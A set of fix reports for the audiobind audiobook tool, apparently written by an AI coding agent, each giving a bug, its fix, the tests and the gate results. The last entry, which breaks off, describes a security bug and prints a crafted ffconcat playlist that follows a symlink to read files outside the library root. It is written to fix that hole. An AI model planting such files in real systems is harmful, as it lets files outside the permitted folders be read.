`State.library_page` at `state.py:906`.

### The problem, reproduced at base

`_page_number` accepts any whole number, including a 4000-digit one, because Python's digit limit is
4300. `render` multiplied it into the offset and passed it to `library_page`, which interpolated
`OFFSET <n>` into the SQL. Past 2**63 − 1 SQLite reads that literal as a REAL, so the request died
with `sqlite3.IntegrityError: datatype mismatch` before the past-the-end correction could run.
`?page=99` was already fine, but `?page=1` followed by 30 zeros was not.

### What changed

- `web.render`: the page is capped at the **whole library's** last page (`total`, which is already
  counted from `state.counts()`) **before** the first query. The selection is never larger than the
  library, so the offset is always a real row count. The existing `page > pages` step then moves the
  page to the selection's own last page, as it did before. This adds no query.
- `State.library_page`: `LIMIT` and `OFFSET` are clamped to `2**63 - 1`, so no caller can build an
  out-of-range literal. `render` is the only caller today.
- No docs change. Behaviour for every page number that worked before is unchanged.

Tests (in `tests/test_audit_p8_ux.py`, `TheLibraryIsBrowsableBeyondTheFirstPage`):
- `test_a_page_number_too_large_for_sqlite_is_the_last_page_not_a_crash`: `?page=` with 31 and 4000
  digits renders the same rows as the last page. A filtered selection (13 rows, 2 pages) at
  `page=10**30` lands on its own last page, the same as `page=99`.
- `test_library_page_keeps_limit_and_offset_inside_sqlites_integer_range`: `library_page` with
  `limit=offset=10**30` gives `(36, [])`, and `limit=10**30, offset=0` gives all 36 rows.

Before the fix (code change stashed, new tests kept):

```
ERROR: ...test_a_page_number_too_large_for_sqlite_is_the_last_page_not_a_crash (digits=31)
sqlite3.IntegrityError: datatype mismatch
ERROR: ...test_a_page_number_too_large_for_sqlite_is_the_last_page_not_a_crash (digits=4000)
sqlite3.IntegrityError: datatype mismatch
ERROR: ...test_a_page_number_too_large_for_sqlite_is_the_last_page_not_a_crash
sqlite3.IntegrityError: datatype mismatch
ERROR: ...test_library_page_keeps_limit_and_offset_inside_sqlites_integer_range
sqlite3.IntegrityError: datatype mismatch
Ran 58 tests in 0.694s
FAILED (errors=4)
```

After: `Ran 58 tests in 0.695s` / `OK`.

Commit: `95e5b2d 2026-12-19-web-15: clamp ?page= against the library before building the SQL offset`

### Gate (on `95e5b2d`)

`python3 -m unittest discover -s tests -q` (full suite, run as a background task):

```
----------------------------------------------------------------------
Ran 4776 tests in 1079.050s

OK

exit=0
```

`python3 docs/verify-page.py`: port 8099 was held by another worktree, so this ran with
`VERIFY_PORT=8157` set inside the runner process. The last lines were:

```
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

exit=0
```

(Its `watcher test (tracker) failed: AssertionError` line is the server's log of the deliberate
fail-closed probe. The check right after it reads `ok`.)

`ruff check .`: `ruff` is not on PATH here, so this used `briefs/tools/ruff_stats_s5.py --base=HEAD`
(ruff 0.17.4). The working tree matches base exactly: `Found 1140 errors.` on both, `E501` 1046 on
both, and no `invalid-syntax` findings. A first draft added one E501 in `state.py`, which was split
before the commit.

`python3 -m tests.matchbench` was not run as a separate step. No matching, tiering or unit selection
changed. The suite's own bench run is in the log: `F decision would_convert_wrong 0`.

### Needs decision

None.

## 2026-12-19-web-14 — LOW BUG — Reconverted books can display obsolete cover art for 24 hours

Target `pass/wq-2026-12-19-web-14` in `/opt/data/wt-wq-2026-12-19-web-14`, base `9d4803b`.
Source `review-2026-12-19-web-5c9f92d.md`. The brief's line numbers had drifted. At base the code is
at `cover_src` `web.py:4932-4937` and the header at `_send_cover` `web.py:14231`. The same
`/cover?path=` URL is also built by `_series_cover_src` at `web.py:5519-5524`.

### What changed

The fix uses the brief's second option, **require cache revalidation for published covers**. The change
is in `Handler._send_cover`, the one place every `/cover?path=` answer comes from, so both URL builders
are covered without touching either.

- `/cover?path=` now answers `Cache-Control: private, no-cache` with an
  `ETag: "<crc32 of resolved path>-<mtime_ns>-<size>"`. If `If-None-Match` matches (strong or `W/`,
  comma list, or `*`), the answer is a bodiless `304` with the same `ETag`/`Cache-Control` and the
  cover's image type. A reconversion that replaces `cover.jpg` changes mtime/size. A switch from the
  ASIN fallback to a published cover changes the path. Either way the next load gets a 200 with the
  new bytes.
- `/cover?asin=` is unchanged at `private, max-age=86400`. That file is keyed by the ASIN, and a new
  edition is a new ASIN, so it is a new URL.
- `Handler._send` sends no `Content-Length` on a 304. RFC 9110 §8.6 allows only the 200's length
  there, and `0` would be wrong. This is the only 304 the server sends.
- `docs/development.md` "Web assets" has a paragraph on how covers are cached.

Tests:
- New `tests/test_web14_cover_revalidate.py` (5 cases): the header and ETag, a 304 on a match (also
  `W/` in a list), a 200 with the new bytes and a new tag after an in-place replacement, a
  same-size replacement 1 ns later still changing the tag, and the ASIN cover keeping its day cache.
- `tests/test_perf_http11.py`: a new live keep-alive case. It gets a 200, then a 304 with no
  `Content-Length` and an empty body, then after replacement a 200 on the **same** connection, which
  proves the 304 doesn't break framing.
- `tests/test_audit_p1.py::test_p1_3_a_cover_is_private_never_public`: its `path=` subtest asserted
  `private, max-age=`, which is the behaviour this finding removes. It now expects `private, no-cache`
  for `path=` and still `private, max-age=` for `asin=`. The test's subject (private, never `public`)
  is unchanged.

Before the fix, the new tests were run against `git archive 9d4803b` (unfixed `audiobind/`, new
tests copied in):

```
FAIL: test_published_cover_must_be_revalidated
ERROR: test_reconverted_cover_is_sent_again
ERROR: test_same_size_same_second_replacement_still_changes_the_tag
ERROR: test_unchanged_cover_answers_not_modified
FAIL: test_published_cover_revalidates_with_a_bodiless_304_on_a_kept_alive_connection
Ran 6 tests in 0.543s
FAILED (failures=2, errors=3)
```

(The 6th case, the ASIN control, passes before and after.)

Commit: `91ae32f 2026-12-19-web-14: published covers revalidate (no-cache + ETag, 304) instead of a 24 h copy`

### Gate (on `91ae32f`)

The first full run at this commit's pre-amend state was **red**: `Ran 4774 tests in 1080.796s`,
`FAILED (failures=1)`. The failure was `test_audit_p1 ... test_p1_3_a_cover_is_private_never_public
(query='path=Child/Echo%20Burning')`, with `AssertionError: False is not true : private, no-cache`,
which is the pinned old header described above. After that test was updated and folded into the
commit, the gate was rerun in full:

```
$ python3 -m unittest discover -s tests -q
Ran 4774 tests in 1081.585s

OK
```

```
$ python3 docs/verify-page.py        # via runpy with VERIFY_PORT on a free port; 8099 was held by another worktree
...
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff` is not on PATH in this sandbox. `briefs/tools/ruff_stats_s5.py --base=9d4803b` (ruff 0.17.4)
gives identical statistics for this tree and base, with no `invalid-syntax`:

```
=== HEAD working tree (/opt/data/wt-wq-2026-12-19-web-14)
1046	E501 	[ ] line-too-long
Found 1140 errors.
=== base 9d4803b
1046	E501 	[ ] line-too-long
Found 1140 errors.
```

(The per-rule counts match line for line: 26 I001, 20 F401, 16 B905, 15 UP031, 4 F541, and so on.)

Not run: `python3 -m tests.matchbench`. Matching, tiering and unit selection are untouched.

### Left for the owner

- Not a blocker. Revalidation means one conditional request per converted cover on each page load, a
  small 304 each, where the day cache used to serve from memory. If that turns out to cost too much on
  a large grid, a revision in the URL would bring the long cache back. That needs the series tile
  (`series.py`) to carry a revision as well as `UnitState`. It is a design choice, not part of this fix.
- The HTML spec lets one open document reuse an image it already decoded for the same URL. A tab that
  stays open across a reconversion and only swaps rows in place may keep the old picture until reload.
  Every new page load gets the new cover. This was not tested in a browser, because the sandbox has
  none.

## 2026-12-17-ux-15 — LOW COPY — Internal matching vocabulary leaks into operator-facing wording

Target `pass/wq-2026-12-17-ux-15` in `/opt/data/wt-wq-2026-12-17-ux-15`, base `302afed`.
Source `review-2026-12-17-ux-b3ac05d.md`. The brief's line numbers had drifted. The cited strings
are at `web.py` 5366/5374/5381/10868/10870/11281/11297/11322 and `advice.py` 308/455/465 at base.

### What changed

Choosing an Audible edition is now described as *choosing* or *keeping* it. "Locked" is left for
metadata field locks only.

| where | was | now |
|---|---|---|
| Use this edition button title (evidence rivals, Other editions seen) | Set this Audible entry as the book's ASIN (locks it), then re-check against it. | Choose this Audible entry as the book's edition, then re-check against it. |
| evidence rivals hint (pinned / not pinned) | …sets … as this book's ASIN, locks it, and re-checks. | …chooses … as this book's edition, keeps it, and re-checks. |
| Other editions seen hint | Using one sets it as this book's ASIN and locks it. | Using one chooses it as this book's edition, and every later scan keeps it. |
| ASIN row hint | Setting it locks the match - every future scan… | Choosing it keeps the match - every future scan… |
| History tab, ASIN you set | You pinned the ASIN. | You chose this edition. |
| History tab, wishlist download | The ASIN was pinned by Audiobind when the wishlist downloaded this book. | Audiobind chose this edition when the wishlist downloaded this book. |
| advice, catalogue unreachable | …the edition we downloaded is still pinned. | …the edition we downloaded is still the one kept for this book. |
| advice, MEDIUM match (auto-convert off / waiting) | Want it locked in? Open Choose the exact Audible edition[ to keep your match]. | Want to keep this match? Open Choose the exact Audible edition. |

The two "Want it locked in?" lines in `advice.py` were not cited. They are the same leak in the
same flow, so they are included here. Nothing else was renamed or restructured. No doc quoted the
changed copy (`docs/using.md` only names the **Use this edition** button), so no doc edit was needed.

Commit: `9f08c18 2026-12-17-ux-15: editions are chosen or kept, not locked or pinned`

### Regression evidence

New test: `tests.test_queue_hygiene.TestVocabulary.test_choosing_an_edition_is_chosen_or_kept_never_locked_or_pinned`.
It renders all three edition lists (pinned evidence rivals, unpinned evidence rivals, and plain
Other editions seen), plus `book_history` for both ASIN sources and `advice.explain` for the
unreachable case and both MEDIUM cases. It asserts that no lock or pin word appears outside the
metadata chip, badge and editor phrases. The existing `test_locked_is_reserved_for_metadata_locks`
allowlist no longer exempts "Setting it locks the match", "for the book (locks it)" or "Want it
locked in?".

With `audiobind/` checked out at `HEAD~1` and the new tests in place, exit 1:

```
FAIL: test_choosing_an_edition_is_chosen_or_kept_never_locked_or_pinned (tests.test_queue_hygiene.TestVocabulary...)
AssertionError: Regex matched: 'locked' matches '(?i)\\b((un)?lock(ed|s|ing)?|pin(s|ned|ning)?)\\b' in ' Audiobind ...
FAIL: test_locked_is_reserved_for_metadata_locks (tests.test_queue_hygiene.TestVocabulary...)
AssertionError: Regex matched: 'locked' matches '(?i)\\b(un)?lock(ed|s|ing)?\\b' in ' Audiobind ...
Ran 4 tests in 0.061s
FAILED (failures=2)
```

With the fix: `Ran 4 tests in 0.049s` / `OK`.

### Gate (on 9f08c18)

`python3 -m unittest discover -s tests -q` (run via the Bash tool's run_in_background):

```
Ran 4768 tests in 1086.942s

OK
```

`python3 docs/verify-page.py`: port 8099 was held by another worktree, so it was run through
runpy with `VERIFY_PORT` set to a free port. Last line:

```
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics` (ruff 0.17.4, via `briefs/tools/ruff_stats_s5.py --base=302afed`):
HEAD has 1046 E501 / 26 I001 / 20 F401 / 16 B905 / 15 UP031 / 4 F541 and 0 invalid-syntax. That
is 1140 in total, against 1141 at base. The one fewer E501 is the shortened button title line.
Every other code count is identical to base.

Matchbench was not run. No matching, tiering or unit-selection code changed; the edits are copy only.

### Needs decision

- On the ASIN row, the chip that keeps a chosen edition still reads **Locked by you** /
  **Unlocked**. A row whose only "lock" is a chosen ASIN also shows the metadata badge **locked**
  ("Some of this book's metadata is locked by you"). That happens because the state stores a chosen
  ASIN as an `asin` field lock (`lock_chip("asin", …)` and `abSetLockChip` in `web.py`). Renaming
  those, e.g. to "Kept by you", or leaving the ASIN out of the badge, changes a shared control and
  the badge rule rather than copy. The owner should decide whether the ASIN chip counts as a
  metadata lock. It is unchanged in this pass.

## 2026-12-17-support-14 — LOW BUG — Audiobookshelf connection test reports success for invalid responses

Target `pass/wq-2026-12-17-support-14` in `/opt/data/wt-wq-2026-12-17-support-14`, base `8f22f4e`.
Source `review-2026-12-17-support-b3ac05d.md`, `audiobind/absscan.py`, `check()`.

### What changed

`_call` turns an empty or non-JSON body into `None` (it has to, because the POST `/scan` calls may
answer with plain text). `check()` then did `or {}`, so a reverse proxy serving its HTML login page
with HTTP 200 read as "Connected, but this Audiobookshelf has no libraries to scan." A new helper,
`_library_list`, accepts only `{"libraries": [...]}` or a bare list. Any other answer (HTML, an
empty body, `null`, a JSON error object, `{"libraries": "..."}`, a scalar) now returns `False`
with "That address answered, but not with an Audiobookshelf library list. Check it points at
Audiobookshelf itself, not a login page or proxy in front of it." A real ABS with zero libraries
still gets the existing "Connected, but ... no libraries" message. `_call`, `libraries()` and
`request_scan()` are unchanged.

Commit: `5055cca 2026-12-17-support-14: ABS connection test requires a real library list`

### Regression evidence

New `tests.test_abs_scan.TestButtonResponseShapeTests`: seven invalid bodies must fail, and four
valid shapes (empty and non-empty, wrapped and bare) must keep their exact messages.

Against the unfixed `absscan.py` (only the fix set aside, new test present), exit 1:

```
AssertionError: True is not false : b'<!doctype html><html><body>Sign in</body></html>'

----------------------------------------------------------------------
Ran 2 tests in 0.002s

FAILED (failures=1)
```

With the fix, `python3 -m unittest tests.test_abs_scan tests.test_audit_top5_abs_redirect
tests.test_audit_top5_abs_scan_order tests.test_error_remedies -q`:

```
Ran 30 tests in 3.870s

OK
```

### Gate (run at `5055cca`)

`python3 -m unittest discover -s tests -q` (exit 0):

```
Ran 4767 tests in 1128.088s

OK
```

`python3 docs/verify-page.py`: the default port 8099 was held by another process
(`OSError: [Errno 98] Address already in use` before any check ran). I re-ran it in-process with
`VERIFY_PORT=8214` via runpy. Last lines:

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .`: `ruff` is not on PATH in this sandbox. I ran ruff 0.17.4 through
`python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=8f22f4e`. HEAD and base statistics are
identical: 1141 findings, 1047 E501, 26 I001, 20 F401, 16 B905, 15 UP031, 4 F541, 2 UP032,
2 B023, 2 W292, 2 UP037, 2 F811, 2 B007, 1 E741, and **0 invalid-syntax**. No new findings.

`python3 -m tests.matchbench`: not run, because nothing touches matching, tiering or unit selection.

### Needs decision

- `request_scan()` (the post-publish scan) still reads a non-JSON `/api/libraries` answer as an
  empty list through `libraries()` and returns "Audiobookshelf has no libraries to scan." That is
  wrong for a proxy login page, but it never reports success and never fails a conversion. Making
  it fail too means choosing a new user-facing reason, since its current fallback is "Could not
  reach Audiobookshelf", which would also be wrong. I left it unchanged for the owner.

# FIXES — pass/wq-2026-12-22-core-9

## 2026-12-22-core-9 — MED BUG — Embedded chapter selection loses navigation for untagged parts

Target `pass/wq-2026-12-22-core-9` in `/opt/data/wt-wq-2026-12-22-core-9`, base `cc3ed36`.
Source `review-2026-12-22-core-cb3584f.md`, `audiobind/encode.py`, `_source_chapters`.

### What changed

The embedded plan could qualify with two chapter markers from a single file while skipping
all chapter boundaries for the rest of the book. `_source_chapters` now adds a filename-based
chapter over the measured duration of every file with no usable embedded markers. It preserves
the tagged chapters and offsets in playback order. The two-marker eligibility threshold counts
only actual embedded markers, preserving existing Audnex and per-file fallback selection.
The correctness notes in `docs/development.md` describe this behavior.

### Regression evidence

`tests.test_chapters.TestSourceEmbedded` now checks a tagged file at each of the beginning,
middle and end of a three-file book. One of the other files has no tags, and the other has a
marker entirely past its measured end. Each case asserts the exact four chapter titles,
starts and ends, spanning the full 900 seconds. A second test checks that zero or one valid
embedded marker still allows Audnex or per-file chapters to win.

`python3 -m unittest tests.test_chapters -v` before the fix (exit 1):

```
FAIL: test_embedded_plan_covers_files_without_usable_tags (tests.test_chapters.TestSourceEmbedded.test_embedded_plan_covers_files_without_usable_tags) (tagged='/src/a.mp3')
FAIL: test_embedded_plan_covers_files_without_usable_tags (tests.test_chapters.TestSourceEmbedded.test_embedded_plan_covers_files_without_usable_tags) (tagged='/src/b.mp3')
FAIL: test_embedded_plan_covers_files_without_usable_tags (tests.test_chapters.TestSourceEmbedded.test_embedded_plan_covers_files_without_usable_tags) (tagged='/src/c.mp3')
----------------------------------------------------------------------
Ran 8 tests in 0.003s

FAILED (failures=3)
```

`python3 -m unittest tests.test_chapters tests.test_chapter_order tests.test_encode_correctness tests.test_source_probe_timeout tests.test_duration_probe_timeout -q`
after the fix (exit 0):

```
----------------------------------------------------------------------
Ran 55 tests in 2.019s

OK
```

### Gate

Gate run after commit `885f763`.

`python3 -m unittest discover -s tests -q` (exit 0)

```
----------------------------------------------------------------------
Ran 4756 tests in 1078.419s

OK
```

The full suite also ran the match benchmark. Its output includes:

```
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
GATE: PASS
```

`VERIFY_PORT=18099 python3 docs/verify-page.py` (exit 0, throwaway state, 249 checks):

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

The verifier also emitted the existing `watcher test (tracker) failed: AssertionError` line
from its failing-tracker scenario.

`ruff check --select E9,F63,F7,F82 .` (exit 0):

```
All checks passed!
```

`ruff check . --statistics` (Ruff 0.17.8, exit 1 for existing lint findings):

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison of full Ruff diagnostics with base `cc3ed36` by path, rule, message and source line:

```
Baseline: 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

All required gates are green. Ruff was run using the existing executable in
`/tmp/support4-lint/bin`. Raw logs are in `/tmp/wq-2026-12-22-core-9-gate/`.

### Needs decision

None for this fix. Previously published affected books would require owner-initiated reconversion.

---

# FIXES — pass/wq-2026-12-22-core-8

## 2026-12-22-core-8 — MED BUG — M4B publication silently loses requested metadata tags

- Target: `/opt/data/wt-wq-2026-12-22-core-8`, branch `pass/wq-2026-12-22-core-8`, base `1b277bb`.
  Fix commit `c331b0c`.
- Source: `review-2026-12-22-core-cb3584f.md`. It cites `audiobind/encode.py` 415-418. At the base,
  `"publisher": book.get("publisherName")` and `"asin": book.get("asin")` sit at lines 424-425 of
  `write_ffmetadata`. No earlier pass had fixed this.

### Root cause

The m4b's tags reach ffmpeg through the ffmetadata input. Without `+use_metadata_tags`, the mp4
muxer writes only the keys it has an iTunes atom for. That flag is banned because it drops the
cover. I reproduced the loss with this container's ffmpeg n9.0.1: title, album, artist,
album_artist, composer, genre, date, grouping, comment and description survived, while
**publisher, asin, narrator and series disappeared**. ffmpeg still exited 0. Output verification
checked duration, chapters and cover but never tags, so the book was published without them.

### What changed

- New `audiobind/mp4tags.py` (stdlib only). `write_tags(path, tags)` adds the publisher and the ASIN
  to `moov/udta/meta/ilst` as the freeform atoms `----:com.apple.iTunes:PUBLISHER` and
  `----:com.apple.iTunes:ASIN`. ffprobe, which Audiobookshelf uses, reads them back as `PUBLISHER` and
  `ASIN`. The publisher also goes into `©pub`, the atom Audible's own files use. This ffprobe build
  does not read `©pub`, which I checked, so the freeform atom is the one verification relies on.
  - Every other byte of `moov` is kept. Writing again replaces the earlier copy instead of adding a
    second one. Missing `udta`, `meta` or `ilst` boxes are created.
  - With `+faststart`, `moov` sits before `mdat`, so growing it moves the media data. Every
    `stco`/`co64` chunk offset behind it is shifted by the same amount. A 32-bit `stco` that would
    overflow is turned into a `co64`, and the size is recalculated until it settles.
  - The rewrite goes to a temp file in the same directory: it is fsynced, then `os.replace`d. When
    `moov` is the last box it is rewritten in place instead.
  - A fragmented file, a file with no `moov` or more than one, or malformed boxes raise `Mp4Error`
    (a `RuntimeError`) and the file is left untouched.
- `audiobind/encode.py`: new `M4B_TAGS` and `tag_m4b(path, tags)`. `_encode` calls it for m4b right
  after ffmpeg, where mp3 calls `id3.write_chapters`. All later checks (duration, chapters, cover)
  therefore run on the final file. `tag_m4b` writes the atoms, then calls `probe_tags`. It raises
  `output tags failed verification: <key> missing|differs` unless every `M4B_TAGS` key the book has a
  value for is read back, and the written publisher and ASIN match exactly. Nothing is published
  after a raise. Narrator and series are not in `M4B_TAGS` on purpose: composer and grouping carry
  them.
- `docs/development.md`, "Notes on correctness": new bullet on the muxer dropping tags and how they
  are now written and checked. `docs/configuration.md` already said the ASIN is in the file's tags;
  for m4b that was false until now.
- Test harnesses that fake ffmpeg (`test_encode_correctness`, `test_mixed_codec_concat`,
  `test_output_format`, `test_pcm_scratch`) write `b"audio"` rather than a real mp4. Their fake
  `Popen` also catches ffprobe's `subprocess.run`. Each one now stubs `encode.tag_m4b` beside its
  existing `probe`/`has_embedded_cover` stubs, 7 lines in total. Their real-ffmpeg paths are left
  unstubbed.

### Tests

New `tests/test_m4b_tags.py` (9 tests):

- `SyntheticMp4Tests` (6), on hand-built boxes:
  - faststart chunk offsets still point at the same sample bytes after `moov` grows;
  - an `stco` entry at `0xFFFFFFF0` becomes `co64` with exactly the new offset;
  - when `moov` comes after `mdat`, no offset moves;
  - writing twice keeps one copy of each atom;
  - a file with no `moov` is refused and left untouched;
  - with nothing to write, the file is not touched.
- `RealEncodeTests` (3), a real `encode.encode` with ffmpeg, a cover and 2 chapters:
  - the published m4b reads back `publisher=Pub & Sons; Ltd` and `asin=B0TESTASIN`, keeps 2 chapters
    and the cover;
  - the decoded PCM is byte-identical before and after the rewrite;
  - an output whose atoms were not written (`write_tags` stubbed) raises
    `publisher missing, asin missing` and nothing is published.

The base `encode` path, simulated by stubbing `encode.tag_m4b` (runner
`/tmp/wq-2026-12-22-core-8_prefix.py`):

```
FAIL: test_published_m4b_carries_publisher_and_asin
AssertionError: None != 'Pub & Sons; Ltd'
FAIL: test_an_output_whose_tags_did_not_land_is_never_published
AssertionError: RuntimeError not raised
Ran 2 tests in 0.810s
FAILED (failures=2)
```

After the fix: `tests.test_m4b_tags` ran 9 tests, `OK`. The 13 encode modules (the 12 that drive
`encode.encode`, plus the new one) ran 179 tests, `OK`. There is also a separate real-ffmpeg check
(`/tmp/wq-2026-12-22-core-8_e2e.py`). It covers three cases: cover with faststart, no cover with
faststart, and cover without faststart. Each one produced the publisher and ASIN, 2 chapters, the
cover when one was given and identical PCM, and a second write replaced the first. It ended `ALL OK`.

### Gate (on `c331b0c`)

```
$ python3 -m unittest discover -s tests -q
Ran 4754 tests in 1079.301s

OK
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

- Each of the three gate commands exited 0. They ran via `python3 -I /tmp/wq-2026-12-22-core-8_gate.py`,
  which sets `VERIFY_PORT=18099` in-process and calls `~/.local/bin/ruff`, because `ruff` is not on PATH.
- verify-page also prints `watcher test (tracker) failed: AssertionError` on stderr. This is the
  pre-existing line that earlier entries below recorded (`web.py` logs it from a scenario that tests a
  failing tracker).
- Full `ruff check . --statistics`, comparing the tree with `HEAD~1` (`briefs/tools/ruff_stats_s5.py`,
  ruff 0.17.4): `Found 1142 errors.` on both sides, 1048 E501 on both sides, and no invalid-syntax.
  `ux9_e501_diff.py HEAD~1` reports no file whose count changed.
- Not run: `tests.matchbench`. No matching, tiering or unit-selection code changed.

### Needs decision (owner)

- **Books already published.** Every m4b converted before this fix lacks the publisher and ASIN
  atoms. This pass does not re-tag existing library files, which would be a write to published
  output. The repair would be `mp4tags.write_tags(path, {"publisher": ..., "asin": ...})`, using each
  book's stored match. Whether to add that as a maintenance action is the owner's call.
- **Audiobookshelf reading the atoms was not checked live.** ffprobe reports them as `PUBLISHER` and
  `ASIN`, and ABS reads tags through ffprobe. I did not test a live ABS scan, because browser and
  live-instance checks are off limits here.
- **Atom names.** `----:com.apple.iTunes:ASIN` and `:PUBLISHER`, plus `©pub`, are a convention, not a
  standard. Other taggers use names such as `AUDIBLE_ASIN` or `LABEL`. If the owner wants a specific
  one, change `mp4tags.ATOMS`.
- **Out of scope, noted:** the mp3 output carries the publisher (TPUB) but no ASIN, because
  `mp3_tags` has no ASIN mapping. This finding was about the m4b path, so I left mp3 as it was.

---

# FIXES — pass/wq-2026-12-22-core-7

## 2026-12-22-core-7 — MED BUG — A spent credit can be followed by an unattended retry

- Target: `/opt/data/wt-wq-2026-12-22-core-7`, branch `pass/wq-2026-12-22-core-7`, base `b5e7bb9`.
  Fix commit `d13274c`.
- Source: `review-2026-12-22-core-cb3584f.md`. Cited `audiobind/watcher.py` (`uncertain=present is None`
  in the `qb.add_torrent` failure branch) and `audiobind/state.py` (`AND handoff_review = 0` in
  `wishlist_parked_before`). Both were still present at the base; no earlier pass had fixed this.

### Root cause

When a credit-bearing `client.download` succeeds, `prepare_tracker_add` writes `spent_at` into the handoff
intent. If the download client then definitely refuses the add (`present` is `False`), the watcher settles
with `uncertain=False`. `settle_tracker_handoff` still writes the spend to `credit_spends` and sets
`wedge_spent = 1`. But it set `handoff_review = int(bool(uncertain))`, which is 0. So
`wishlist_parked_before` listed the row 24 h later, auto-retry moved it back to **wanted**, and the next
cycle could buy the torrent again with a second credit.

### What changed

- `state.settle_tracker_handoff`: `handoff_review` is now `uncertain or (status == error and spent_at)`.
  Any failed handoff whose credit is on the ledger waits for an explicit Retry or re-queue. The fix sits
  in the shared settle step, so every caller of it is covered, not only this one branch. A settle to
  **downloading** is unchanged. The ledger is unchanged too: the spend is still counted exactly once.
- `watcher._one`: the refusal note now also says "The book is not retried on its own." when a credit was
  used, so the note matches the hold.
- `docs/acquisition.md` (handoff paragraph): documents the hold for a definite refusal after a credit
  download. A refused add that asked for no credit stays eligible for auto-retry.

### Tests

`tests/test_watcher_uncertain_handoff.py`, new `TestRejectedAfterSpend`:

- `test_a_definite_client_refusal_after_a_credit_download_is_held`: covers a credit download followed by
  `fail_add`. It checks that the row is **error**, the note says "not retried on its own", one spend is
  counted, `handoff_review = 1`, and the row is absent from `wishlist_parked_before` even 100 h later. An
  auto-retry cycle moves 0 rows. An explicit Retry still clears the hold.
- `test_a_client_refusal_of_a_free_torrent_is_still_auto_retried`: control case. No credit means no hold,
  and auto-retry moves the row.

Run against the base source (`audiobind/` set aside with a uniquely tagged `git stash push`, then
restored with `git stash apply <sha>` and that entry dropped):

```
FAIL: test_a_definite_client_refusal_after_a_credit_download_is_held (tests.test_watcher_uncertain_handoff.TestRejectedAfterSpend...)
Ran 2 tests in 0.037s
FAILED (failures=1)
```

After the fix: `tests.test_watcher_uncertain_handoff` `Ran 11 tests`, `OK`. The four watcher modules
(`test_watcher`, `_uncertain_handoff`, `_auto_retry`, `_untrackable_handoff`) ran 80 tests, `OK`.

### Gate (on `d13274c`)

```
$ python3 -m unittest discover -s tests -q
Ran 4745 tests in 1083.173s

OK
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

- The full suite started on the first commit of this fix. The `docs/acquisition.md` paragraph was then
  amended into the same commit, giving `d13274c`. The code under test is identical. The three modules
  that read `acquisition.md` (`test_onboarding_copy`, `test_search_category`, `test_setup_checks`) were
  re-run on the final tree: `Ran 167 tests`, `OK`.
- Full `ruff check . --statistics`, worktree vs `HEAD~1` (`briefs/tools/ruff_stats_s5.py`, ruff 0.17.4):
  identical counts on both sides. `Found 1142 errors.`: 1048 E501, 26 I001, 20 F401, 16 B905, 15 UP031,
  4 F541, no invalid-syntax.
- verify-page and ruff ran through `python3 -I` runners in /tmp (`wq-2026-12-22-core-7_verify_page.py`
  sets `VERIFY_PORT=18099` in-process; `wq-2026-12-22-core-7_ruff_gate.py` calls `~/.local/bin/ruff`).
  `ruff` is not on PATH here.
- Not run: `tests.matchbench`. No matching, tiering or unit-selection code changed.

### Needs decision (owner)

- **Rows already parked before this fix.** A live DB may already hold an **error** row from this path
  (note contains "did not take it", `wedge_spent = 1`, `handoff_review = 0`). Such a row stays eligible for
  auto-retry, because the `handoff_review` backfill runs only when the column is first added. I did not
  add a startup data migration that rewrites live rows. If wanted, a one-off
  `UPDATE wishlist SET handoff_review = 1 WHERE status = 'error' AND wedge_spent = 1 AND handoff_review = 0
  AND note LIKE '%did not take it%'` would hold them. Alternatively, check the Wishlist error rows by hand
  before the next auto-retry window.

---

# FIXES — pass/wq-2026-12-22-core-6

## 2026-12-22-core-6 — MED SECURITY — Nested media playlists can bypass source-root containment

- Target: `/opt/data/wt-wq-2026-12-22-core-6`, branch `pass/wq-2026-12-22-core-6`, base `1268b3c`.
  Fix commit `f7cc511`.
- Source: `review-2026-12-22-core-cb3584f.md`, cited `audiobind/pipeline.py:67-76` (`media_path`),
  `audiobind/encode.py:541-553` (the concat input), `audiobind/probe.py:30`
  (`PROTOCOL_WHITELIST = ["-protocol_whitelist", "file,pipe"]`). These lines still matched at the base
  and no earlier pass had fixed this.

### Root cause

`media_path` resolves the path it is given and checks that it is inside the library or watch-folder
root. ffmpeg and ffprobe were then free to choose any demuxer for that file, and the protocol whitelist
still lets a demuxer open any *local* file. A playlist demuxer opens further files that `media_path`
never sees.

Reproduced on this sandbox's ffmpeg 9.0.1. The setup is `Author/Book/02.mp3` containing
`ffconcat version 1.0` / `file 'link/secret.mp3'` / `duration 30`, where `Author/Book/link` is a
symlink to a folder outside the library. Concat's default safe mode checks only the spelling of the
name, not where it resolves.

